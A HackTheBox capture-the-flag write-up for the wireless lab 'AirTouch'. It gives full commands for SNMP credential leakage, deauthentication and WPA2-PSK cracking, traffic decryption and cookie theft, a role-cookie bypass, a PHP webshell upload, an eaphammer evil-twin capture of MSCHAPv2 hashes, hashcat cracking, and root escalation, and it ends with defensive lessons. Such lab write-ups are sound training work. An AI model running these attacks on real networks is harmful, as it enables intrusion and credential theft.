---
tags:
  - CTF
  - HackTheBox
  - writeup
  - snmp
  - wireless
  - wpa2-psk
  - wpa2-enterprise
  - evil-twin
  - eaphammer
  - aircrack-ng
  - cookie-manipulation
  - file-upload
  - traffic-decryption
  - pivoting
  - netntlm
  - peap-mschapv2
  - 802.1x
difficulty: Medium
platform: HackTheBox
date: 2026-04-04
status: Pwned ✅
flags:
  user: 5d0e66ffcf271ec0845c6ccaeecf2dda
  root: 65719bd1d574281fb3da606b069347ff
---

# AirTouch — HackTheBox

---

## Summary

AirTouch is a multi-container wireless security challenge involving three segmented VLANs: Consultant, Tablets, and Corporate. Initial access comes through SNMP enumeration on the only exposed service (SSH + SNMP), which leaks plaintext credentials in the sysDescription OID. From the Consultant container, the attack pivots through two WiFi networks: first cracking a WPA2-PSK network (AirTouch-Internet) to reach a router management panel, then exploiting an evil twin attack against a WPA2-Enterprise network (AirTouch-Office) using stolen RADIUS certificates and eaphammer to capture NTLMv1 hashes. The full chain involves wireless traffic decryption, cookie manipulation, PHP webshell upload, config file credential harvesting, and enterprise credential cracking across three Docker containers before reaching root on the MGT AP.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `5d0e66ffcf271ec0845c6ccaeecf2dda` |
| Root flag | `65719bd1d574281fb3da606b069347ff` |

---

## Enumeration

```bash
echo "<IP> AirTouch.htb" | sudo tee -a /etc/hosts
```

```bash
nmap -p- -sV -sC <IP>
# Open ports:
# 22/tcp - OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
```

Only SSH on TCP. A UDP scan revealed SNMP on port 161:

```bash
sudo nmap -sU --top-ports 100 -T4 <IP>
# 161/udp - open - snmp
```

SNMP walk with the `public` community string leaked credentials directly in the sysDescription OID:

```bash
snmpwalk -v2c -c public <IP> .
# iso.3.6.1.2.1.1.1.0 = STRING: "The default consultant password is: RxBlZhLmOkacNWScmZ6D (change it after use it)"
# iso.3.6.1.2.1.1.4.0 = STRING: "admin@AirTouch.htb"
# iso.3.6.1.2.1.1.5.0 = STRING: "Consultant"
```

---

## Step 1 — SSH into the Consultant Container

```bash
ssh consultant@<IP>
# Password: RxBlZhLmOkacNWScmZ6D
```

The Consultant container had full sudo (`(ALL) NOPASSWD: ALL`) but no flags, `.bash_history` symlinked to `/dev/null`, and a Docker-generated `/etc/resolv.conf`. Two PNG files in the home directory provided the network diagram: three VLANs (Consultant 172.20.1.0/24, Tablets 192.168.3.0/24, Corp 10.10.10.0/24) connected by two WiFi networks (AirTouch-Internet PSK, AirTouch-Office 802.1X).

The container had seven `wlan` interfaces (mac80211_hwsim simulated radios) and the full aircrack-ng suite plus eaphammer pre-installed.

> [!note] **Simulated Wireless in Docker**
> The mac80211_hwsim driver creates virtual WiFi radios in the Linux kernel. This lets HTB simulate full 802.11 environments (scanning, handshakes, deauths, evil twins) without physical hardware.

---

## Step 2 — Wireless Scanning and Target Identification

```bash
ip link set wlan0 up
iw dev wlan0 scan | grep -E "SSID|signal|freq|BSS |RSN|Authentication"
```

Discovered networks:

| SSID | Channel | Freq | Auth | Role |
|------|---------|------|------|------|
| AirTouch-Internet | 6 | 2437 MHz | WPA2-PSK | Tablets VLAN gateway |
| AirTouch-Office | 44 | 5220 MHz | WPA2-Enterprise (802.1X) | Corp VLAN gateway |
| vodafoneFB6N | 1 | 2412 MHz | WPA2-PSK | Decoy (same AP) |
| MOVISTAR_FG68 | 3 | 2422 MHz | WPA2-PSK | Decoy (same AP) |
| WIFI-JOHN | 6 | 2437 MHz | WPA2-PSK | Decoy (no clients) |
| MiFibra-24-D4VY | 9 | 2452 MHz | WPA2-PSK | Decoy (same AP) |

> [!tip] **802.1X vs PSK in Scan Output**
> Look at the "Authentication suites" line in the scan output. PSK means a shared passphrase. IEEE 802.1X means enterprise (RADIUS-backed), which requires username/password or certificate authentication and cannot be cracked with a simple handshake capture.

---

## Step 3 — WPA2-PSK Handshake Capture and Crack (AirTouch-Internet)

```bash
mkdir -p ~/ctf/airtouch

# Put wlan0 into monitor mode
airmon-ng start wlan0

# Capture on channel 6 targeting AirTouch-Internet
airodump-ng -c 6 --bssid f0:9f:c2:a3:f1:a7 -w ~/ctf/airtouch/airtouch-internet wlan0mon
```

One client was associated: `28:6C:07:FE:A3:22`. Deauthentication forced a handshake:

```bash
# In a second shell
aireplay-ng -0 5 -a f0:9f:c2:a3:f1:a7 -c 28:6C:07:FE:A3:22 wlan0mon
```

After `WPA handshake:` appeared in airodump, cracked with rockyou:

```bash
aircrack-ng -w /root/eaphammer/wordlists/rockyou.txt ~/ctf/airtouch/airtouch-internet-01.cap
# KEY FOUND! [ challenge ]
```

> [!warning] **Empty Capture Files on Restart**
> If airodump-ng is killed and restarted, it increments the capture file number (-01, -02, etc.). The first file may be empty. Always check file sizes and try the largest .cap file when cracking.

---

## Step 4 — Connect to AirTouch-Internet and Reach the Tablets VLAN

```bash
airmon-ng stop wlan0mon

cat > /tmp/airtouch-internet.conf << 'EOF'
network={
    ssid="AirTouch-Internet"
    psk="challenge"
    key_mgmt=WPA-PSK
}
EOF

wpa_supplicant -B -i wlan0 -c /tmp/airtouch-internet.conf
dhclient wlan0
# Assigned IP: 192.168.3.48/24
```

Scanning the Tablets VLAN found only the gateway:

```bash
nmap -sV -sC 192.168.3.1
# 22/tcp - SSH (OpenSSH 8.2p1)
# 53/tcp - DNS (dnsmasq 2.90)
# 80/tcp - HTTP (Apache 2.4.41) - "WiFi Router Configuration" - login.php
```

---

## Step 5 — Decrypt Wireless Traffic to Steal Web Session

The tablet client (`28:6C:07:FE:A3:22`) was periodically hitting the web panel. With the known PSK, captured traffic could be decrypted:

```bash
# Monitor channel 6 to capture data traffic
airmon-ng start wlan4
airodump-ng -c 6 --bssid f0:9f:c2:a3:f1:a7 -w ~/ctf/airtouch/airtouch-data wlan4mon
# Let it capture for a few minutes to catch HTTP traffic
```

Then decrypted using the PSK:

```bash
airdecap-ng -e "AirTouch-Internet" -p challenge ~/ctf/airtouch/airtouch-data-01.cap
strings ~/ctf/airtouch/airtouch-data-01-dec.cap | grep -i "cookie\|PHPSESSID"
```

This revealed a valid session cookie:

```
Cookie: PHPSESSID=lhm12ju1drcb3anq56d7gqpqk1; UserRole=user
```

> [!important] **WPA2-PSK Traffic Decryption**
> When you know the PSK and capture the 4-way handshake, airdecap-ng can decrypt all data frames in the capture. This is why enterprise WiFi (802.1X) exists: per-user session keys prevent one user from decrypting another's traffic.

---

## Step 6 — Cookie Replay and Role Escalation on Router Web Panel

Replayed the stolen session cookie:

```bash
curl -s -b "PHPSESSID=lhm12ju1drcb3anq56d7gqpqk1; UserRole=user" http://192.168.3.1/index.php
# "Hello, manager (user)!"
```

The `UserRole` cookie was client-controlled. Changed it to `admin`:

```bash
curl -s -b "PHPSESSID=lhm12ju1drcb3anq56d7gqpqk1; UserRole=admin" http://192.168.3.1/index.php
# "Hello, manager (admin)!"
# Now shows: Upload Configuration File form
```

> [!warning] **Client-Side Role Enforcement**
> The web app stored the user's role in a cookie rather than server-side session data. This is a textbook broken access control vulnerability. Changing the cookie value from `user` to `admin` bypassed authorization entirely.

---

## Step 7 — PHP Webshell Upload on PSK Router (User Flag)

The upload form blocked `.php` and `.html` extensions but accepted `.phtml`:

```bash
cat > /tmp/shell.phtml << 'EOF'
<?php system($_GET['cmd']); ?>
EOF

curl -s -b "PHPSESSID=lhm12ju1drcb3anq56d7gqpqk1; UserRole=admin" \
  -F "fileToUpload=@/tmp/shell.phtml" \
  -F "submit=Upload File" \
  http://192.168.3.1/index.php
# "The file shell.phtml has been uploaded to folder uploads/"

curl -s "http://192.168.3.1/uploads/shell.phtml?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Reading the login.php source via the webshell revealed commented-out credentials:

```bash
curl -s "http://192.168.3.1/uploads/shell.phtml?cmd=cat+/var/www/html/login.php"
# 'manager' => array('password' => '2wLFYNh4TSTgA5sNgT4', 'role' => 'user')
# /*'user' => array('password' => 'JunDRDZKHDnpkpDDvay', 'role' => 'admin'),*/
```

SSH to the PSK router with the commented-out creds:

```bash
ssh user@192.168.3.1
# Password: JunDRDZKHDnpkpDDvay
# sudo su -> root
cat /root/user.txt
# 5d0e66ffcf271ec0845c6ccaeecf2dda
```

> [!tip] **Always Read Application Source**
> Commented-out code in production applications frequently contains old credentials, debug endpoints, or disabled features that provide privilege escalation paths.

---

## Step 8 — Harvesting Hostapd Configs and RADIUS Certificates

As root on the PSK AP, all WiFi configurations were in `/root/psk/`:

```bash
cat /root/psk/hostapd_wpa.conf   # AirTouch-Internet PSK: challenge
cat /root/psk/hostapd_other*.conf # All neighbor network PSKs
```

A cert sync script revealed SSH credentials to the Corp network:

```bash
cat /root/send_certs.sh
# REMOTE_USER="remote"
# REMOTE_PASSWORD="xGgWEwqUpfoOVsLeROeG"
# sshpass -p "$REMOTE_PASSWORD" scp -r "$LOCAL_FOLDER" "$REMOTE_USER@10.10.10.1:$REMOTE_PATH"
```

The RADIUS server certificates were in `/root/certs-backup/`:

```bash
ls /root/certs-backup/
# ca.crt  ca.conf  server.conf  server.crt  server.csr  server.ext  server.key
```

> [!important] **Server Private Key = Full Impersonation**
> Having the RADIUS server's private key and CA certificate means you can stand up a rogue AP that clients will trust completely. Their TLS validation will pass because the certificate chain is legitimate.

---

## Step 9 — Evil Twin Attack with Legitimate Certificates (AirTouch-Office)

Copied the certs from the PSK AP to the Consultant container, then launched eaphammer with the real RADIUS certificates:

```bash
# On the Consultant container
cd /root/eaphammer
./eaphammer -i wlan1 -c 44 --auth wpa-eap -e "AirTouch-Office" --creds \
  --server-cert /tmp/server.crt \
  --ca-cert /tmp/ca.crt \
  --private-key /tmp/server.key \
  --negotiate balanced
```

Deauthenticated enterprise clients from the real AP to force them onto the rogue:

```bash
# Fix monitor interface to correct channel
iwconfig wlan3mon channel 44
aireplay-ng -0 0 -a ac:8b:a9:f3:a1:13 wlan3mon
```

Captured MSCHAPv2 credentials:

```
domain\username:  AirTouch\r4ulcl
challenge:        1e:75:05:b5:ee:8e:54:57
response:         1a:7e:ad:ff:45:3b:c4:57:73:6a:c9:d6:1c:cc:00:a4:3e:77:18:88:95:e9:87:f3
hashcat NETNTLM:  r4ulcl::::1a7eadff453bc457736ac9d61ccc00a43e77188895e987f3:1e7505b5ee8e5457
```

> [!warning] **Evil Twin Captures Your Own Interface**
> If you run wpa_supplicant on the same box as the rogue AP, your own WiFi interface may connect to your fake AP. Check the captured MAC address against your own interfaces before cracking. Our first capture was our own failed auth from wlan5.

---

## Step 10 — Cracking NTLMv1 and Connecting to AirTouch-Office

Rockyou didn't crack the hash, but a custom wordlist of all discovered passwords worked:

```bash
echo 'r4ulcl::::1a7eadff453bc457736ac9d61ccc00a43e77188895e987f3:1e7505b5ee8e5457' > ~/ctf/airtouch/r4ulcl.txt
hashcat -m 5500 ~/ctf/airtouch/r4ulcl.txt ~/ctf/airtouch/custom_wordlist.txt
# Cracked: laboratory
```

Connected to the enterprise network using the domain-prefixed identity:

```bash
cat > /tmp/airtouch-office.conf << 'EOF'
network={
    ssid="AirTouch-Office"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="AirTouch\r4ulcl"
    password="laboratory"
    phase2="auth=MSCHAPV2"
    ca_cert="/tmp/ca.crt"
}
EOF

wpa_supplicant -B -i wlan3 -c /tmp/airtouch-office.conf
dhclient wlan3
# Assigned IP: 10.10.10.83/24
```

> [!tip] **Domain Prefix in EAP Identity**
> WPA2-Enterprise with PEAP-MSCHAPv2 often requires the domain prefix in the identity field (e.g., `AirTouch\r4ulcl` not just `r4ulcl`). If auth fails without error details, try adding or removing the domain prefix.

---

## Step 11 — SSH to MGT AP and Privilege Escalation (Root Flag)

SSH to the Corp network using the credentials from `send_certs.sh`:

```bash
ssh remote@10.10.10.1
# Password: xGgWEwqUpfoOVsLeROeG
```

The EAP user database on the MGT AP contained plaintext admin credentials:

```bash
cat /etc/hostapd/hostapd_wpe.eap_user
# "AirTouch\r4ulcl"  MSCHAPV2  "laboratory" [2]
# "admin"            MSCHAPV2  "xMJpzXt4D9ouMuL3JJsMriF7KZozm7" [2]
```

Switched to admin and escalated to root:

```bash
su - admin
# Password: xMJpzXt4D9ouMuL3JJsMriF7KZozm7
sudo -i
cat /root/root.txt
# 65719bd1d574281fb3da606b069347ff
```

---

## Attack Chain Summary

```
SNMP port 161 → sysDescription leaks consultant password
→ SSH as consultant → Docker container (no flags)
→ 7x wlan interfaces → WiFi scanning
→ AirTouch-Internet (WPA2-PSK, ch6)
    → Deauth client → capture handshake → aircrack-ng → PSK: challenge
    → Connect to Tablets VLAN (192.168.3.0/24)
    → Decrypt captured traffic with known PSK → steal session cookie
    → Cookie replay → UserRole=admin escalation
    → .phtml webshell upload → RCE as www-data
    → Read login.php source → commented-out creds
    → SSH as user → sudo root → user flag
    → /root/send_certs.sh → SSH creds for Corp + RADIUS certs
→ AirTouch-Office (WPA2-Enterprise 802.1X, ch44)
    → Evil twin with stolen RADIUS certs (eaphammer)
    → Deauth enterprise clients → capture NTLMv1 hash
    → Crack hash (hashcat -m 5500) → password: laboratory
    → Connect with domain-prefixed identity
    → SSH to 10.10.10.1 as remote
    → Read EAP user database → admin password
    → su admin → sudo root → root flag
```

---

## Key Concepts

**SNMP Information Disclosure**
SNMP community strings like `public` are default read-only credentials that many administrators forget to change or restrict. The sysDescription OID (1.3.6.1.2.1.1.1.0) is often used for inventory notes but can contain sensitive information like passwords, as shown here. SNMP v1/v2c transmits community strings in plaintext, making it a high-value target on any engagement.

**WPA2-PSK Traffic Decryption with airdecap-ng**
When you possess the WPA2-PSK passphrase and have captured the 4-way handshake between the AP and a client, airdecap-ng can decrypt all data frames in the capture. This is a fundamental weakness of PSK-based WiFi: every user shares the same key material, so any authenticated user can decrypt any other user's traffic if they capture the handshake. This is the primary reason enterprise networks use 802.1X, which generates per-user, per-session encryption keys.

**Evil Twin Attacks Against WPA2-Enterprise**
WPA2-Enterprise (802.1X) uses PEAP or EAP-TLS to authenticate users via a RADIUS server. An evil twin attack stands up a rogue AP with the same SSID. The critical factor is the server certificate: if the client validates the CA chain (which enterprise supplicants should), a self-signed cert gets rejected. However, if the attacker possesses the legitimate server certificate and private key (as in this room), clients trust the rogue AP completely and submit their credentials. This is why RADIUS private keys must be protected with the same rigor as domain controller keys.

**NTLMv1 Hash Capture via PEAP-MSCHAPv2**
When a client authenticates to a WPA2-Enterprise AP using PEAP with MSCHAPv2 as the inner authentication method, the client sends an NTLMv1 challenge-response hash. This hash can be captured by a rogue AP and cracked offline. NTLMv1 is significantly weaker than NTLMv2 and does not include the server challenge in the hash computation, making it faster to crack. Modern environments should enforce NTLMv2 or better yet, certificate-based EAP-TLS.

**Client-Side Authorization via Cookies**
The router web panel stored the user's role in a client-controlled cookie (`UserRole=user`). This is a classic broken access control pattern. Authorization decisions must always be validated server-side against session data, never trusted from client-supplied values like cookies, hidden form fields, or HTTP headers.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning, service enumeration (TCP and UDP) |
| `snmpwalk` | SNMP enumeration with community string |
| `airmon-ng` | Enable/disable monitor mode on wireless interfaces |
| `airodump-ng` | Wireless traffic capture and client enumeration |
| `aireplay-ng` | Deauthentication attacks to force handshake/reconnection |
| `aircrack-ng` | WPA2-PSK handshake cracking |
| `airdecap-ng` | Decrypt captured WPA2 traffic with known PSK |
| `wpa_supplicant` | Connect to WPA2-PSK and WPA2-Enterprise networks |
| `dhclient` | DHCP client for obtaining IP addresses |
| `eaphammer` | Evil twin AP for WPA2-Enterprise credential capture |
| `hashcat` | NTLMv1 hash cracking (mode 5500) |
| `curl` | HTTP requests, cookie replay, file upload |
| `iw` | Wireless interface scanning and configuration |

---

## Lessons Learned

1. **SNMP is a goldmine on minimal attack surfaces.** When only SSH is exposed on TCP, always run a UDP scan. SNMP with default community strings is one of the most common quick wins in network pentesting, and the information disclosed can range from system descriptions to running process command lines with embedded credentials.

2. **Decrypting PSK WiFi traffic is trivial with the passphrase.** Once you crack a WPA2-PSK key, you can decrypt all captured traffic for any client whose handshake you recorded. This makes PSK networks fundamentally unsuitable for environments where users should not be able to intercept each other's traffic.

3. **Evil twin attacks require matching the client's expectations.** Self-signed certificates get rejected by properly configured enterprise supplicants. The attack only succeeds when you either downgrade the EAP method (GTC downgrade), find clients with disabled certificate validation, or possess the legitimate server certificate and private key.

4. **Always build a custom wordlist from discovered credentials.** Rockyou failed to crack the NTLMv1 hash, but a targeted wordlist built from all passwords found during the engagement cracked it instantly. Password reuse across systems and services is the norm, not the exception.

5. **Multi-hop pivots require careful interface management.** With seven virtual wireless interfaces, it was easy to accidentally connect to your own rogue AP or exhaust usable interfaces. Plan which interface serves which purpose before launching attacks, and verify captured credentials are from real clients, not your own failed auth attempts.

---

*HackTheBox — AirTouch | Pwned*
